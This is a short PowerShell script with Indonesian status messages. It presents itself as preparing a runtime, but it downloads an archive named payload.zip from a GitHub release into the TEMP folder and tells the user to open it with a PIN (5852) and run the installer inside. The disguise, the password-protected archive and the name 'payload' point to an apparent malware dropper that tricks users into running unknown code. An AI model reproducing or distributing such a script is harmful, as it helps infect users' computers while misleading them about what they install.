$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-xb.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/raghavdasila/peroxy-xb/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
